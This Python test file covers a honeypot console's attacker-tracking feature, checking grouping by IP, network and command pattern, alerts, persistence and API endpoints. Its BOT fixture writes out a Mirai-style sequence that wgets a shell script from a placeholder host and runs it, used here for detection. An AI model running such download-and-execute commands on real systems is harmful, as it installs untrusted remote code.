"""Tracked actors: saving, recognising again, alerts, editing, persistence, endpoints."""

import asyncio
import json
import sqlite3
import threading

import pytest
from aiohttp.test_utils import TestClient, TestServer
from test_console_v2 import make_web, rec

from flensburg.console.correlate import Correlator, command_sequence, pattern_id
from flensburg.console.tracked import TrackedActors, TrackedError

T = 1_800_000_000.0
BOT = ["enable", "system", "shell", "sh", "cd /tmp", "wget http://192.0.2.99/b.sh", "sh b.sh"]


def fresh():
    db = sqlite3.connect(":memory:", check_same_thread=False, isolation_level=None)
    return db, threading.Lock()


def commands_pid():
    return pattern_id("commands", command_sequence(BOT)[0])


def test_recognises_members_networks_and_patterns():
    db, lock = fresh()
    tr = TrackedActors(db, lock)
    a = tr.create("Mirai one", ips=["198.51.100.1"], nets=["203.0.113.0/24"],
                  patterns=[(commands_pid(), "commands: enable ; system ; shell")])
    e = {"ip": "198.51.100.1", "t": T}
    assert tr.observe(e, []) == [] and e["ac"] == [a.id, "Mirai one"] and "acn" not in e
    # A new address with the same commands joins, flagged as automatic; one alert.
    e = {"ip": "192.0.2.5", "t": T + 10, "a": "vps"}
    alerts = tr.observe(e, [(commands_pid(), "commands", "enable ; system ; shell")])
    assert e["acn"] == 1 and a.members["192.0.2.5"].how == "auto"
    assert alerts and alerts[0]["title"] == "Mirai one: 1 new address"
    # In the network: joins as "network", no second alert within the hour.
    e = {"ip": "203.0.113.9", "t": T + 20}
    assert tr.observe(e, []) == [] and a.members["203.0.113.9"].how == "network"
    # Back after two days: one alert, "is back".
    alerts = tr.observe({"ip": "198.51.100.1", "t": T + 2 * 86400}, [])
    assert alerts[0]["title"] == "Mirai one is back"
    # Others are untouched.
    other = {"ip": "192.0.2.200", "t": T}
    assert tr.observe(other, []) == [] and "ac" not in other


def test_critical_and_off():
    db, lock = fresh()
    tr = TrackedActors(db, lock)
    tr.create("Loud", alert="critical", ips=["198.51.100.1"],
              patterns=[(commands_pid(), "commands")])
    alerts = tr.observe({"ip": "192.0.2.5", "t": T}, [(commands_pid(), "commands", "x")])
    assert alerts[0]["level"] == "critical"
    tr2 = TrackedActors(*fresh())
    tr2.create("Quiet", alert="off", ips=["198.51.100.1"],
               patterns=[(commands_pid(), "commands")])
    assert tr2.observe({"ip": "192.0.2.5", "t": T}, [(commands_pid(), "commands", "x")]) == []


def test_persistence_edit_merge_delete():
    db, lock = fresh()
    tr = TrackedActors(db, lock)
    a = tr.create("A", ips=["198.51.100.1"])
    b = tr.create("B", ips=["198.51.100.2"], note="seen in Nov")
    tr.observe({"ip": "198.51.100.1", "t": T}, [])
    tr.flush()
    again = TrackedActors(db, lock)
    assert again.actors[a.id].members["198.51.100.1"].n == 1
    assert again.actors[a.id].days[int(T // 86400)] == [1, 1, 0]
    with pytest.raises(TrackedError):
        tr.create("a", ips=["192.0.2.1"])  # names are unique, ignoring case
    with pytest.raises(TrackedError):
        tr.create("C", ips=["not-an-ip"])
    with pytest.raises(TrackedError):
        tr.update(a.id, add_nets=["10.0.0.0/8"])  # too wide
    tr.update(a.id, name="A prime", add_ips=["192.0.2.7"], remove_ips=["198.51.100.1"])
    assert set(tr.actors[a.id].members) == {"192.0.2.7"}
    merged = tr.merge(b.id, a.id)
    assert set(merged.members) == {"192.0.2.7", "198.51.100.2"} and b.id not in tr.actors
    assert merged.note == "seen in Nov" and tr.by_ip["198.51.100.2"] == a.id
    tr.delete(a.id)
    assert not tr.actors and TrackedActors(db, lock).actors == {}


def test_hub_marks_records_and_endpoints(tmp_path):
    corr = Correlator(10 ** 9)
    hub, web = make_web(tmp_path, correlator=corr)
    hub.correlator = corr
    hub.tracked = TrackedActors(hub.store.db, hub.store.lock)
    r = rec(1, ip="198.51.100.1", port=23, kind="session")
    r["detail"] = {"commands": BOT, "logins": [["root", "x"]], "logged_in": True}
    hub.publish("vps", r)

    async def run():
        async with TestClient(TestServer(web.app())) as client:
            h = {"X-Requested-With": "flensburg"}
            d = await (await client.get("/api/actors/dossier?w=0&ips=198.51.100.1")).json()
            anchors = [p["id"] for p in d["patterns"] if p["suggested"]]
            assert commands_pid() in anchors
            r = await client.post("/api/tracked", headers=h, json={
                "name": "Bot X", "ips": ["198.51.100.1"], "patterns": anchors})
            assert r.status == 200, await r.text()
            aid = (await r.json())["id"]
            bad = await client.post("/api/tracked", headers=h, json={"name": "x", "ips": []})
            assert bad.status == 400
            # The next session from a new address is recognised.
            r2 = rec(2, ip="192.0.2.44", port=23, kind="session")
            r2["detail"] = {"commands": BOT}
            hub.publish("vps", r2)
            e = json.loads(hub.buffer[-1])
            assert e["ac"] == [aid, "Bot X"] and e["acn"] == 1 and "actor:new" in e["why"]
            assert e["iv"] >= 2
            lst = await (await client.get("/api/tracked")).json()
            assert lst["rows"][0]["ips"] == 2 and lst["rows"][0]["auto"] == 1
            assert "192.0.2.44" in lst["rows"][0]["alive"]
            r = await client.patch(f"/api/tracked/{aid}", headers=h,
                                   json={"remove_ips": ["192.0.2.44"], "alert": "critical"})
            assert r.status == 200 and (await r.json())["ips"] == 1
            r = await client.delete(f"/api/tracked/{aid}", headers=h)
            assert r.status == 200
            assert (await client.get(f"/api/tracked/{aid}")).status == 404
    asyncio.run(run())
